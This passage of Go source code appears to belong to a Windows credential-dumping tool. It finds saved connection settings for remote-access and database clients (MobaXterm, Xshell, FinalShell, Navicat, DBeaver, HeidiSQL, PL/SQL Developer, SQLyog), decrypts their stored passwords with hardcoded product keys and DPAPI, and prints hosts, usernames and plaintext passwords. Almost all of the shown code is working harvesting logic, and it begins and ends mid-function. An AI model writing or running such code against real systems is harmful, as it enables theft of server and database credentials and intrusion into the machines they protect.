	ivIn := make([]byte, 16)
	ivOut := make([]byte, 16)
	block.Encrypt(ivOut, ivIn)
	iv := ivOut[:16]

	cipherBytes, err := base64.StdEncoding.DecodeString(ciphertext)
	if err != nil {
		return ""
	}

	return aesCFBDecrypt(cipherBytes, aesKey, iv)
}

// Without master password: key derivation from SessionP
func decryptMobaXtermNoMaster(sessionP, ciphertext string) string {
	// Pad SessionP to 20 chars
	for len(sessionP) < 20 {
		sessionP += sessionP
	}
	sessionP = sessionP[:20]

	s2 := (os.Getenv("USERNAME") + os.Getenv("USERDOMAIN"))
	for len(s2) < 20 {
		s2 += " "
	}
	s2 = s2[:20]

	keySpace := []string{strings.ToUpper(sessionP), strings.ToLower(sessionP)}
	key := []byte("0d5e9n1348/U2+67")
	validChars := "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz+/"

	for i := 0; i < len(key); i++ {
		potentialChar := keySpace[(i+1)%2][i%20]
		if !strings.ContainsRune(string(key), rune(potentialChar)) && strings.ContainsRune(validChars, rune(potentialChar)) {
			key[i] = potentialChar
		}
	}

	keySet := make(map[byte]bool)
	for _, k := range key {
		keySet[k] = true
	}

	var filtered []byte
	for i := 0; i < len(ciphertext); i++ {
		if keySet[ciphertext[i]] {
			filtered = append(filtered, ciphertext[i])
		}
	}

	if len(filtered)%2 != 0 || len(filtered) == 0 {
		return ""
	}

	keyCopy := make([]byte, len(key))
	copy(keyCopy, key)

	var pt []byte
	for i := 0; i < len(filtered); i += 2 {
		l := indexOf(keyCopy, filtered[i])
		keyCopy = rotateRight(keyCopy)
		h := indexOf(keyCopy, filtered[i+1])
		keyCopy = rotateRight(keyCopy)
		if l < 0 || h < 0 {
			return ""
		}
		pt = append(pt, byte(16*h+l))
	}
	return string(pt)
}

func indexOf(b []byte, v byte) int {
	for i, x := range b {
		if x == v {
			return i
		}
	}
	return -1
}

func rotateRight(b []byte) []byte {
	r := make([]byte, len(b))
	copy(r[1:], b[:len(b)-1])
	r[0] = b[len(b)-1]
	return r
}

func dpapiDecryptWithEntropy(data, entropy []byte) ([]byte, error) {
	var in, out, ent DATA_BLOB
	in.cbData = uint32(len(data))
	if len(data) > 0 {
		in.pbData = uintptr(unsafe.Pointer(&data[0]))
	}
	if len(entropy) > 0 {
		ent.cbData = uint32(len(entropy))
		ent.pbData = uintptr(unsafe.Pointer(&entropy[0]))
	}
	ret, _, err := procCryptUnprotectData.Call(
		uintptr(unsafe.Pointer(&in)), 0,
		uintptr(unsafe.Pointer(&ent)), 0, 0, 0,
		uintptr(unsafe.Pointer(&out)),
	)
	if ret == 0 {
		return nil, fmt.Errorf("CryptUnprotectData: %v", err)
	}
	defer procLocalFree.Call(out.pbData)
	result := make([]byte, out.cbData)
	copy(result, unsafe.Slice((*byte)(unsafe.Pointer(out.pbData)), out.cbData))
	return result, nil
}

func aesCFBDecrypt(data, key, iv []byte) string {
	block, err := aes.NewCipher(key)
	if err != nil {
		return ""
	}
	dec := make([]byte, len(data))
	stream := cipher.NewCFBDecrypter(block, iv)
	stream.XORKeyStream(dec, data)
	return strings.TrimRight(string(dec), "\x00")
}

// ========================================================================
// Xmanager/Xshell — .xsh/.xfp files + SHA256 + RC4
// ========================================================================

type xmanagerEntry struct {
	Name     string
	Version  string
	Host     string
	Port     string
	Username string
	Password string
}

func printXmanager() {
	fmt.Println("--- Xmanager/Xshell ---")
	entries := getXmanager()
	if len(entries) == 0 {
		fmt.Println("  (no sessions found)")
		return
	}
	fmt.Printf("  %-25s %-20s %-6s %-15s %s\n", "Name", "Host", "Port", "Username", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 90))
	for _, e := range entries {
		fmt.Printf("  %-25s %-20s %-6s %-15s %s\n",
			truncateString(e.Name, 23), truncateString(e.Host, 18), e.Port,
			truncateString(e.Username, 13), e.Password)
	}
}

func getXmanager() []xmanagerEntry {
	docs, _ := os.UserHomeDir()
	docPath := filepath.Join(docs, "Documents")

	var files []string
	// Search for .xsh (Xshell) and .xfp (Xftp) files
	for _, ext := range []string{".xsh", ".xfp"} {
		m, _ := filepath.Glob(filepath.Join(docPath, "**", "*"+ext))
		files = append(files, m...)
	}
	if len(files) == 0 {
		return nil
	}

	sid := getCurrentUserSID()

	var entries []xmanagerEntry
	for _, f := range files {
		e := parseXmanagerFile(f, sid)
		if e.Host != "" {
			entries = append(entries, e)
		}
	}
	return entries
}

func getCurrentUserSID() string {
	var token windows.Token
	if err := windows.OpenProcessToken(windows.CurrentProcess(), windows.TOKEN_QUERY, &token); err != nil {
		return ""
	}
	defer token.Close()
	tu, err := token.GetTokenUser()
	if err != nil {
		return ""
	}
	return tu.User.Sid.String()
}

func parseXmanagerFile(path, sid string) xmanagerEntry {
	data, err := os.ReadFile(path)
	if err != nil {
		return xmanagerEntry{}
	}
	content := string(data)
	e := xmanagerEntry{Name: filepath.Base(path)}
	e.Version = extractValue(content, "Version=")
	e.Host = extractValue(content, "Host=")
	e.Username = extractValue(content, "UserName=")
	rawPwd := extractValue(content, "Password=")
	e.Port = extractValue(content, "Port=")

	if rawPwd == "" || len(rawPwd) <= 3 {
		return e
	}
	e.Password = decryptXmanager(e.Version, e.Username, sid, rawPwd)
	return e
}

func extractValue(content, prefix string) string {
	re := regexp.MustCompile(prefix + "(.*)")
	m := re.FindStringSubmatch(content)
	if len(m) < 2 {
		return ""
	}
	return strings.TrimSpace(m[1])
}

func decryptXmanager(version, username, sid, rawPwd string) string {
	data, err := base64.StdEncoding.DecodeString(rawPwd)
	if err != nil || len(data) < 32 {
		return ""
	}
	pwdData := data[:len(data)-32] // strip trailing checksum

	var key []byte
	switch {
	case strings.HasPrefix(version, "5.0") || version == "4" || version == "3" || version == "2" || strings.HasPrefix(version, "2") || strings.HasPrefix(version, "3") || strings.HasPrefix(version, "4"):
		h := sha256.Sum256([]byte("!X@s#h$e%l^l&"))
		key = h[:]
	case strings.HasPrefix(version, "5.1") || strings.HasPrefix(version, "5.2"):
		h := sha256.Sum256([]byte(sid))
		key = h[:]
	case strings.HasPrefix(version, "5") || strings.HasPrefix(version, "6") || strings.HasPrefix(version, "7.0"):
		h := sha256.Sum256([]byte(username + sid))
		key = h[:]
	case strings.HasPrefix(version, "7") || strings.HasPrefix(version, "8"):
		// reverse username + sid, then reverse again
		strkey1 := reverseString(username) + sid
		strkey2 := reverseString(strkey1)
		h := sha256.Sum256([]byte(strkey2))
		key = h[:]
	default:
		return fmt.Sprintf("[unsupported version: %s]", version)
	}

	dec := rc4Crypt(key, pwdData)
	return fmt.Sprintf("[%s] %s", version, string(dec))
}

func reverseString(s string) string {
	r := []rune(s)
	slices.Reverse(r)
	return string(r)
}

// RC4
func rc4Crypt(key, data []byte) []byte {
	s := make([]byte, 256)
	for i := range s {
		s[i] = byte(i)
	}
	j := byte(0)
	for i := 0; i < 256; i++ {
		j = (j + s[i] + key[i%len(key)]) & 255
		s[i], s[j] = s[j], s[i]
	}
	out := make([]byte, len(data))
	i, j := byte(0), byte(0)
	for idx := range data {
		i = (i + 1) & 255
		j = (j + s[i]) & 255
		s[i], s[j] = s[j], s[i]
		out[idx] = data[idx] ^ s[(s[i]+s[j])&255]
	}
	return out
}

// ========================================================================
// FinalShell — JSON config + DES + JavaRng
// ========================================================================

type finalShellEntry struct {
	Path     string
	Host     string
	Port     int
	UserName string
	Password string
}

func printFinalShell() {
	fmt.Println("--- FinalShell ---")
	entries := getFinalShell()
	if len(entries) == 0 {
		fmt.Println("  (no connections found)")
		return
	}
	fmt.Printf("  %-30s %-20s %-6s %-15s %s\n", "Path", "Host", "Port", "Username", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 90))
	for _, e := range entries {
		fmt.Printf("  %-30s %-20s %-6d %-15s %s\n",
			truncateString(e.Path, 28), truncateString(e.Host, 18), e.Port,
			truncateString(e.UserName, 13), e.Password)
	}
}

func getFinalShell() []finalShellEntry {
	connPath := filepath.Join(os.Getenv("LOCALAPPDATA"), "finalshell", "conn")
	if _, err := os.Stat(connPath); err != nil {
		return nil
	}

	configs, _ := filepath.Glob(filepath.Join(connPath, "**", "*_connect_config.json"))
	var entries []finalShellEntry
	for _, f := range configs {
		data, err := os.ReadFile(f)
		if err != nil {
			continue
		}
		var cfg struct {
			Host     string `json:"host"`
			Port     int    `json:"port"`
			UserName string `json:"user_name"`
			Password string `json:"password"`
		}
		if err := json.Unmarshal(data, &cfg); err != nil {
			continue
		}
		if cfg.Host == "" || cfg.UserName == "" {
			continue
		}
		pwd := decodeFinalShell(cfg.Password)
		rel, _ := filepath.Rel(connPath, f)
		entries = append(entries, finalShellEntry{
			Path:     rel,
			Host:     cfg.Host,
			Port:     cfg.Port,
			UserName: cfg.UserName,
			Password: pwd,
		})
	}
	return entries
}

func decodeFinalShell(data string) string {
	if data == "" {
		return ""
	}
	buf, err := base64.StdEncoding.DecodeString(data)
	if err != nil || len(buf) < 8 {
		return ""
	}
	head := buf[:8]
	body := buf[8:]
	randKey := finalShellRandomKey(head)
	dec := finalShellDESDecrypt(body, randKey)
	return string(dec)
}

func finalShellDESDecrypt(data, key []byte) []byte {
	if len(key) < 8 {
		return nil
	}
	block, err := des.NewCipher(key[:8])
	if err != nil {
		return nil
	}
	dec := make([]byte, len(data))
	for i := 0; i < len(data); i += 8 {
		end := i + 8
		if end > len(data) {
			end = len(data)
		}
		block.Decrypt(dec[i:end], data[i:end])
	}
	// Remove PKCS7 padding
	if len(dec) > 0 {
		padLen := int(dec[len(dec)-1])
		if padLen > 0 && padLen <= 8 {
			dec = dec[:len(dec)-padLen]
		}
	}
	return dec
}

func finalShellRandomKey(head []byte) []byte {
	ks := int64(3680984568597093857) / int64(newJavaRng(int64(head[5])&0x7F).nextInt(127))
	rng := newJavaRng(ks)
	t := int(head[0]) & 0xFF
	for i := 0; i < t; i++ {
		rng.nextLong()
	}
	n := rng.nextLong()
	r2 := newJavaRng(n)
	ld := []int64{
		int64(head[4]), r2.nextLong(), int64(head[7]), int64(head[3]),
		r2.nextLong(), int64(head[1]), rng.nextLong(), int64(head[2]),
	}

	var keyData []byte
	for _, l := range ld {
		b := make([]byte, 8)
		binary.BigEndian.PutUint64(b, uint64(l))
		keyData = append(keyData, b...)
	}
	h := md5.Sum(keyData)
	return h[:]
}

type javaRng struct {
	seed int64
}

func newJavaRng(seed int64) *javaRng {
	return &javaRng{seed: (seed ^ 0x5DEECE66D) & ((1 << 48) - 1)}
}

func (r *javaRng) next(bits int) int32 {
	r.seed = (r.seed*0x5DEECE66D + 0xB) & ((1 << 48) - 1)
	return int32(uint64(r.seed) >> (48 - bits))
}

func (r *javaRng) nextInt(bound int) int32 {
	if bound <= 0 {
		return 0
	}
	r2 := r.next(31)
	m := bound - 1
	if bound&m == 0 {
		return int32((int64(bound) * int64(r2)) >> 31)
	}
	for {
		u := r2
		r2 = r.next(31)
		if u-int32(r2%int32(bound))+int32(m) >= 0 {
			return r2 % int32(bound)
		}
	}
}

func (r *javaRng) nextLong() int64 {
	return (int64(r.next(32)) << 32) + int64(r.next(32))
}

// ========================================================================
// Navicat — Blowfish CBC with SHA1("3DC5CA39") key
// ========================================================================

type navicatEntry struct {
	DatabaseType string
	ServerName   string
	Host         string
	Username     string
	Password     string
}

func printNavicat() {
	fmt.Println("--- Navicat ---")
	entries := getNavicat()
	if len(entries) == 0 {
		fmt.Println("  (no connections found)")
		return
	}
	fmt.Printf("  %-15s %-25s %-20s %-15s %s\n", "DB Type", "Server", "Host", "Username", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 100))
	for _, e := range entries {
		fmt.Printf("  %-15s %-25s %-20s %-15s %s\n",
			e.DatabaseType, truncateString(e.ServerName, 23), truncateString(e.Host, 18),
			truncateString(e.Username, 13), e.Password)
	}
}

var navicatRegKeys = map[string]string{
	"Navicat":        "MySql",
	"NavicatMSSQL":   "SQL Server",
	"NavicatOra":     "Oracle",
	"NavicatPG":      "pgsql",
	"NavicatMARIADB": "MariaDB",
	"NavicatMONGODB": "MongoDB",
	"NavicatSQLite":  "SQLite",
}

func getNavicat() []navicatEntry {
	var entries []navicatEntry
	bf := newNavicatBlowfish()

	for nk, dbType := range navicatRegKeys {
		subKey := `Software\PremiumSoft\` + nk + `\Servers`
		var k windows.Handle
		err := windows.RegOpenKeyEx(windows.HKEY_CURRENT_USER, windows.StringToUTF16Ptr(subKey), 0, windows.KEY_READ, &k)
		if err != nil {
			continue
		}
		defer windows.RegCloseKey(k)

		var idx uint32
		for {
			var nameBuf [256]uint16
			var nameLen uint32 = 256
			err = windows.RegEnumKeyEx(k, idx, &nameBuf[0], &nameLen, nil, nil, nil, nil)
			if err != nil {
				break
			}
			idx++

			var sk windows.Handle
			err = windows.RegOpenKeyEx(k, windows.StringToUTF16Ptr(syscall.UTF16ToString(nameBuf[:nameLen])), 0, windows.KEY_READ, &sk)
			if err != nil {
				continue
			}
			host := readRegString(sk, "Host")
			user := readRegString(sk, "UserName")
			pwd := readRegString(sk, "Pwd")
			windows.RegCloseKey(sk)

			if pwd != "" {
				dec := bf.decrypt(pwd)
				entries = append(entries, navicatEntry{
					DatabaseType: dbType,
					ServerName:   syscall.UTF16ToString(nameBuf[:nameLen]),
					Host:         host,
					Username:     user,
					Password:     dec,
				})
			}
		}
	}
	return entries
}

type navicatBlowfish struct {
	bf *blowfish
}

func newNavicatBlowfish() *navicatBlowfish {
	h := sha1.Sum([]byte("3DC5CA39"))
	nb := &navicatBlowfish{bf: newBlowfish()}
	nb.bf.init(h[:])
	return nb
}

func (nb *navicatBlowfish) decrypt(ciphertext string) string {
	data, err := hex.DecodeString(ciphertext)
	if err != nil || len(data) == 0 {
		return ""
	}

	blockSize := 8
	cv := make([]byte, blockSize)
	for i := range cv {
		cv[i] = 0xFF
	}
	nb.bf.encryptBlock(cv, 0, cv, 0)

	var ret []byte
	nBlocks := len(data) / blockSize
	left := len(data) % blockSize

	for i := 0; i < nBlocks; i++ {
		temp := data[i*blockSize : (i+1)*blockSize]
		temp2 := make([]byte, blockSize)
		copy(temp2, temp)

		dec := make([]byte, blockSize)
		nb.bf.decryptBlock(temp, 0, dec, 0)
		xorBytes(dec, cv, blockSize)
		ret = append(ret, dec...)
		xorBytes(cv, temp2, blockSize)
	}

	if left > 0 {
		temp := make([]byte, blockSize)
		copy(temp, data[nBlocks*blockSize:])
		nb.bf.encryptBlock(cv, 0, cv, 0)
		xorBytes(temp, cv, blockSize)
		ret = append(ret, temp[:left]...)
	}

	return strings.TrimRight(string(ret), "\x00")
}

func xorBytes(a, b []byte, n int) {
	for i := 0; i < n && i < len(a) && i < len(b); i++ {
		a[i] ^= b[i]
	}
}

// ========================================================================
// DBeaver — AES-256-CBC decrypt credentials-config.json
// ========================================================================

type dBeaverEntry struct {
	Host     string
	Username string
	Password string
}

func printDBeaver() {
	fmt.Println("--- DBeaver ---")
	entries := getDBeaver()
	if len(entries) == 0 {
		fmt.Println("  (no connections found)")
		return
	}
	fmt.Printf("  %-50s %-20s %s\n", "Host/URL", "Username", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 90))
	for _, e := range entries {
		fmt.Printf("  %-50s %-20s %s\n",
			truncateString(e.Host, 48), truncateString(e.Username, 18), e.Password)
	}
}

func getDBeaver() []dBeaverEntry {
	dbeaverDataPath := findDBeaverDataPath()
	if dbeaverDataPath == "" {
		return nil
	}
	wsPath := findDBeaverWorkspace(dbeaverDataPath)
	if wsPath == "" {
		return nil
	}

	sourcesPath := filepath.Join(wsPath, "General", ".dbeaver", "data-sources.json")
	credsPath := filepath.Join(wsPath, "General", ".dbeaver", "credentials-config.json")

	if _, err := os.Stat(sourcesPath); err != nil {
		return nil
	}
	if _, err := os.Stat(credsPath); err != nil {
		return nil
	}

	key, _ := hex.DecodeString("babb4a9f774ab853c96c2d653dfe544a")
	iv, _ := hex.DecodeString("00000000000000000000000000000000")

	encData, err := os.ReadFile(credsPath)
	if err != nil {
		return nil
	}

	block, _ := aes.NewCipher(key)
	mode := cipher.NewCBCDecrypter(block, iv)
	dec := make([]byte, len(encData))
	mode.CryptBlocks(dec, encData)
	// Remove PKCS7 padding
	padLen := int(dec[len(dec)-1])
	if padLen > 0 && padLen <= len(dec) {
		dec = dec[:len(dec)-padLen]
	}

	var credsJSON map[string]interface{}
	if err := json.Unmarshal(dec, &credsJSON); err != nil {
		return nil
	}

	sourcesData, _ := os.ReadFile(sourcesPath)

	var entries []dBeaverEntry
	for key, val := range credsJSON {
		conn, ok := val.(map[string]interface{})
		if !ok {
			continue
		}
		connInfo, ok := conn["#connection"].(map[string]interface{})
		if !ok {
			continue
		}
		user, _ := connInfo["user"].(string)
		pwd, _ := connInfo["password"].(string)
		if user == "" || pwd == "" {
			continue
		}
		host := extractHostFromSource(sourcesData, key)
		entries = append(entries, dBeaverEntry{Host: host, Username: user, Password: pwd})
	}
	return entries
}

func findDBeaverDataPath() string {
	appData := os.Getenv("APPDATA")
	dp := filepath.Join(appData, "DBeaverData")
	if _, err := os.Stat(dp); err == nil {
		return dp
	}
	return ""
}

func findDBeaverWorkspace(base string) string {
	for _, ws := range []string{"workspace6", "workspace", "workspace7", "workspace8"} {
		p := filepath.Join(base, ws)
		if _, err := os.Stat(p); err == nil {
			return p
		}
	}
	return ""
}

func extractHostFromSource(data []byte, connKey string) string {
	// Try to find URL in sources JSON
	re := regexp.MustCompile(`"` + regexp.QuoteMeta(connKey) + `"\s*:\s*\{[^}]*?"url"\s*:\s*"([^"]+)"`)
	m := re.FindSubmatch(data)
	if len(m) >= 2 {
		return string(m[1])
	}
	return "Unknown"
}

// ========================================================================
// HeidiSQL — Simple hex + XOR
// ========================================================================

type heidiSQLEntry struct {
	ServerName  string
	ServiceType string
	Host        string
	Port        string
	UserName    string
	Password    string
}

func printHeidiSQL() {
	fmt.Println("--- HeidiSQL ---")
	entries := getHeidiSQL()
	if len(entries) == 0 {
		fmt.Println("  (no connections found)")
		return
	}
	fmt.Printf("  %-25s %-15s %-20s %-6s %-15s %s\n", "Server", "Type", "Host", "Port", "Username", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 100))
	for _, e := range entries {
		fmt.Printf("  %-25s %-15s %-20s %-6s %-15s %s\n",
			truncateString(e.ServerName, 23), e.ServiceType, truncateString(e.Host, 18),
			e.Port, truncateString(e.UserName, 13), e.Password)
	}
}

var heidiSQLTypes = map[int]string{
	0: "mysql", 1: "mysql-named-pipe", 2: "mysql-ssh",
	3: "mssql-named-pipe", 4: "mssql", 5: "mssql-spx-ipx",
	6: "mssql-banyan-vines", 7: "mssql-windows-rpc", 8: "postgres",
}

func getHeidiSQL() []heidiSQLEntry {
	var k windows.Handle
	err := windows.RegOpenKeyEx(windows.HKEY_CURRENT_USER, windows.StringToUTF16Ptr(`Software\HeidiSQL\Servers`), 0, windows.KEY_READ, &k)
	if err != nil {
		return nil
	}
	defer windows.RegCloseKey(k)

	var entries []heidiSQLEntry
	var idx uint32
	for {
		var nameBuf [256]uint16
		var nameLen uint32 = 256
		err := windows.RegEnumKeyEx(k, idx, &nameBuf[0], &nameLen, nil, nil, nil, nil)
		if err != nil {
			break
		}
		idx++
		var sk windows.Handle
			err = windows.RegOpenKeyEx(k, windows.StringToUTF16Ptr(syscall.UTF16ToString(nameBuf[:nameLen])), 0, windows.KEY_READ, &sk)
		if err != nil {
			continue
		}
		host := readRegString(sk, "Host")
		user := readRegString(sk, "User")
		port := readRegString(sk, "Port")
		encPwd := readRegString(sk, "Password")
		dbType, _ := strconv.Atoi(readRegString(sk, "NetType"))
		winAuth, _ := strconv.Atoi(readRegString(sk, "WindowsAuth"))
		windows.RegCloseKey(sk)

		if host == "" || user == "" || encPwd == "" || len(encPwd) <= 1 {
			continue
		}
		if dbType > 3 && dbType < 7 && winAuth == 1 {
			continue
		}

		dec := decryptHeidiSQL(encPwd)
		st := heidiSQLTypes[dbType]
		if st == "" {
			st = fmt.Sprintf("Unknown(%d)", dbType)
		}
		entries = append(entries, heidiSQLEntry{
			ServerName:  syscall.UTF16ToString(nameBuf[:nameLen]),
			ServiceType: st,
			Host:        host,
			Port:        port,
			UserName:    user,
			Password:    dec,
		})
	}
	return entries
}

func decryptHeidiSQL(enc string) string {
	if len(enc) <= 1 {
		return ""
	}
	key := int(enc[len(enc)-1] - '0')
	hexStr := enc[:len(enc)-1]
	data, err := hex.DecodeString(hexStr)
	if err != nil {
		return ""
	}
	for i := range data {
		data[i] = data[i] - byte(key)
	}
	return string(data)
}

// ========================================================================
// PL/SQL Developer — user.prefs with custom digit decryption
// ========================================================================

type plsqLEntry struct {
	DisplayName string
	Username    string
	Password    string
	Database    string
	ConnectAs   string
}

func printPLSQLDeveloper() {
	fmt.Println("--- PL/SQL Developer ---")
	entries := getPLSQLDeveloper()
	if len(entries) == 0 {
		fmt.Println("  (no connections found)")
		return
	}
	fmt.Printf("  %-25s %-20s %-20s %s\n", "Name", "Username", "Database", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 90))
	for _, e := range entries {
		fmt.Printf("  %-25s %-20s %-20s %s\n",
			truncateString(e.DisplayName, 23), truncateString(e.Username, 18),
			truncateString(e.Database, 18), e.Password)
	}
}

func getPLSQLDeveloper() []plsqLEntry {
	appData := os.Getenv("APPDATA")
	userName := os.Getenv("USERNAME")

	var files []string
	for _, ver := range []string{"", "14", "13", "12", "11", "10", "9", "8"} {
		verFolder := "PLSQL Developer"
		if ver != "" {
			verFolder = "PLSQL Developer " + ver
		}
		p := filepath.Join(appData, verFolder, "Preferences", userName, "user.prefs")
		if _, err := os.Stat(p); err == nil {
			files = append(files, p)
		}
	}
	if len(files) == 0 {
		// Search for *PLSQL* directories
		entries, _ := os.ReadDir(appData)
		for _, e := range entries {
			if !e.IsDir() || !strings.Contains(strings.ToUpper(e.Name()), "PLSQL") {
				continue
			}
			prefsDir := filepath.Join(appData, e.Name(), "Preferences")
			if userDirs, err := os.ReadDir(prefsDir); err == nil {
				for _, ud := range userDirs {
					if ud.IsDir() {
						p := filepath.Join(prefsDir, ud.Name(), "user.prefs")
						if _, err := os.Stat(p); err == nil {
							files = append(files, p)
						}
					}
				}
			}
		}
	}

	var entries []plsqLEntry
	for _, f := range files {
		entries = append(entries, parsePLSQLPrefs(f)...)
	}
	return entries
}

func parsePLSQLPrefs(path string) []plsqLEntry {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil
	}
	lines := strings.Split(string(data), "\n")

	var entries []plsqLEntry
	var currentBlock string
	var conn *struct {
		displayName string
		username    string
		password    string
		database    string
		connectAs   string
	}

	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		if line[0] == '[' {
			if conn != nil && conn.password != "" {
				dec := decryptPLSQL(conn.password)
				if dec != "" {
					entries = append(entries, plsqLEntry{
						DisplayName: conn.displayName,
						Username:    conn.username,
						Password:    dec,
						Database:    conn.database,
						ConnectAs:   conn.connectAs,
					})
				}
			}
			conn = nil
			currentBlock = line[1 : len(line)-1]
			continue
		}

		switch currentBlock {
		case "Connections":
			parts := strings.SplitN(line, "=", 2)
			if len(parts) != 2 {
				continue
			}
			key, val := strings.TrimSpace(parts[0]), strings.TrimSpace(parts[1])
			if key == "DisplayName" {
				if conn != nil && conn.password != "" {
					dec := decryptPLSQL(conn.password)
					if dec != "" {
						entries = append(entries, plsqLEntry{
							DisplayName: conn.displayName,
							Username:    conn.username,
							Password:    dec,
							Database:    conn.database,
							ConnectAs:   conn.connectAs,
						})
					}
				}
				conn = &struct {
					displayName string
					username    string
					password    string
					database    string
					connectAs   string
				}{displayName: val}
			} else if conn != nil {
				switch key {
				case "Username":
					conn.username = val
				case "Password":
					conn.password = val
				case "Database":
					conn.database = val
				case "ConnectAs":
					conn.connectAs = val
				}
			}
		case "LogonHistory":
			if dec := decryptPLSQL(line); dec != "" {
				// Try to parse username/password@database
				if u, p, d, c := parseLogonHistory(dec); u != "" {
					entries = append(entries, plsqLEntry{
						DisplayName: "LogonHistory",
						Username:    u,
						Password:    p,
						Database:    d,
						ConnectAs:   c,
					})
				}
			}
		}
	}

	// Last connection
	if conn != nil && conn.password != "" {
		if dec := decryptPLSQL(conn.password); dec != "" {
			entries = append(entries, plsqLEntry{
				DisplayName: conn.displayName,
				Username:    conn.username,
				Password:    dec,
				Database:    conn.database,
				ConnectAs:   conn.connectAs,
			})
		}
	}
	return entries
}

func parseLogonHistory(dec string) (user, pass, db, connectAs string) {
	if strings.Contains(dec, "@") {
		userEnd := strings.Index(dec, "/")
		if userEnd > 0 {
			user = dec[:userEnd]
			dbStart := strings.Index(dec, "@")
			if dbStart > userEnd {
				pass = dec[userEnd+1 : dbStart]
				asIdx := strings.Index(strings.ToLower(dec[dbStart:]), " as ")
				if asIdx >= 0 {
					db = dec[dbStart+1 : dbStart+asIdx]
					connectAs = strings.TrimSpace(dec[dbStart+asIdx:])
				} else {
					db = dec[dbStart+1:]
				}
				return
			}
		}
	}
	// Comma-separated: user,pass,db[,connectAs]
	parts := strings.Split(dec, ",")
	if len(parts) >= 3 {
		return parts[0], parts[1], parts[2], ""
	}
	return "", "", "", ""
}

func decryptPLSQL(enc string) string {
	if len(enc) < 4 {
		return ""
	}
	// Ensure all digits
	for _, c := range enc {
		if c < '0' || c > '9' {
			return ""
		}
	}
	// Parse groups of 4 digits
	parts := make([]int, 0, len(enc)/4)
	for i := 0; i+4 <= len(enc); i += 4 {
		n, _ := strconv.Atoi(enc[i : i+4])
		parts = append(parts, n)
	}
	if len(parts) < 2 {
		return ""
	}
	key := parts[0]
	parts = parts[1:]
	var result []byte
	for i, n := range parts {
		mask := (n - 1000) ^ (key + (i+1)*10)
		result = append(result, byte(mask>>4))
	}
	return string(result)
}

// ========================================================================
// SQLyog — sqlyog.ini + Old/New decryption
// ========================================================================

type sqlyogEntry struct {
	Name        string
	Host        string
	Port        string
	UserName    string
	Password    string
	Database    string
	IsEncrypted string
}

func printSQLyog() {
	fmt.Println("--- SQLyog ---")
	entries := getSQLyog()
	if len(entries) == 0 {
		fmt.Println("  (no connections found)")
		return
	}
	fmt.Printf("  %-25s %-20s %-6s %-15s %-15s %s\n", "Name", "Host", "Port", "Username", "DB", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 100))
	for _, e := range entries {
		fmt.Printf("  %-25s %-20s %-6s %-15s %-15s %s\n",
			truncateString(e.Name, 23), truncateString(e.Host, 18), e.Port,
			truncateString(e.UserName, 13), truncateString(e.Database, 13), e.Password)
	}
}

var sqlyogKey = []byte{0x29, 0x23, 0xBE, 0x84, 0xE1, 0x6C, 0xD6, 0xAE, 0x52, 0x90, 0x49, 0xF1, 0xC9, 0xBB, 0x21, 0x8F}
var sqlyogIV = []byte{0xB3, 0xA6, 0xDB, 0x3C, 0x87, 0x0C, 0x3E, 0x99, 0x24, 0x5E, 0x0D, 0x1C, 0x06, 0xB7, 0x47, 0xDE}

func getSQLyog() []sqlyogEntry {
	iniPath := filepath.Join(os.Getenv("APPDATA"), "SQLyog", "sqlyog.ini")
	data, err := os.ReadFile(iniPath)
	if err != nil {
		return nil
	}
	return parseSQLyogIni(string(data))
}

func parseSQLyogIni(content string) []sqlyogEntry {
	var entries []sqlyogEntry
	sections := parseINISections(content)

	for name, kv := range sections {
		if strings.EqualFold(name, "default") {
			continue
		}
		pwd, hasPwd := kv["Password"]
		if !hasPwd || pwd == "" {
			continue
		}
		isEnc := kv["Isencrypted"] == "1"

		var dec string
		if isEnc {
			dec = decryptSQLyogNew(pwd)
		} else {
			dec = decryptSQLyogOld(pwd)
		}

		entries = append(entries, sqlyogEntry{
			Name:        kv["Name"],
			Host:        kv["Host"],
			Port:        kv["Port"],
			UserName:    kv["User"],
			Password:    dec,
			Database:    kv["Database"],
			IsEncrypted: map[bool]string{true: "Yes", false: "No"}[isEnc],
		})
	}
	return entries
}

func parseINISections(content string) map[string]map[string]string {
	result := make(map[string]map[string]string)
	current := "default"
	result[current] = make(map[string]string)

	for _, line := range strings.Split(content, "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, ";") {
			continue
		}
		if strings.HasPrefix(line, "[") && strings.HasSuffix(line, "]") {
			current = line[1 : len(line)-1]
			if _, ok := result[current]; !ok {
				result[current] = make(map[string]string)
			}
			continue
		}
		if parts := strings.SplitN(line, "=", 2); len(parts) == 2 {
			k := strings.TrimSpace(parts[0])
			v := strings.TrimSpace(parts[1])
			// Strip quotes
			if len(v) >= 2 && ((v[0] == '"' && v[len(v)-1] == '"') || (v[0] == '\'' && v[len(v)-1] == '\'')) {
				v = v[1 : len(v)-1]
			}
			result[current][k] = v
		}
	}
	return result
}

func decryptSQLyogOld(text string) string {
	data, err := base64.StdEncoding.DecodeString(text)
	if err != nil {
		return ""
	}
	for i := range data {
		data[i] = (data[i] << 1) | (data[i] >> 7)
	}
	return string(data)
}

func decryptSQLyogNew(text string) string {
	data, err := base64.StdEncoding.DecodeString(text)
	if err != nil {
		return ""
	}
	block, err := aes.NewCipher(sqlyogKey)
	if err != nil {
		return ""
	}
	// AES-128-CFB (CFB with 128-bit feedback, not 8-bit)
	stream := cipher.NewCFBDecrypter(block, sqlyogIV)
	dec := make([]byte, len(data))
	stream.XORKeyStream(dec, data)
	return strings.TrimRight(string(dec), "\x00")
}

// ========================================================================
// Blowfish implementation (ported from GodInfo)
// ========================================================================

type blowfish struct {
	p          [18]uint32
	s0, s1, s2, s3 [256]uint32
	iv         []byte
}

func newBlowfish() *blowfish {
	return &blowfish{}
}

func (bf *blowfish) init(key []byte) {
	copy(bf.p[:], blowfishPBox[:])
	copy(bf.s0[:], blowfishSBox[0*256:1*256])
	copy(bf.s1[:], blowfishSBox[1*256:2*256])
	copy(bf.s2[:], blowfishSBox[2*256:3*256])
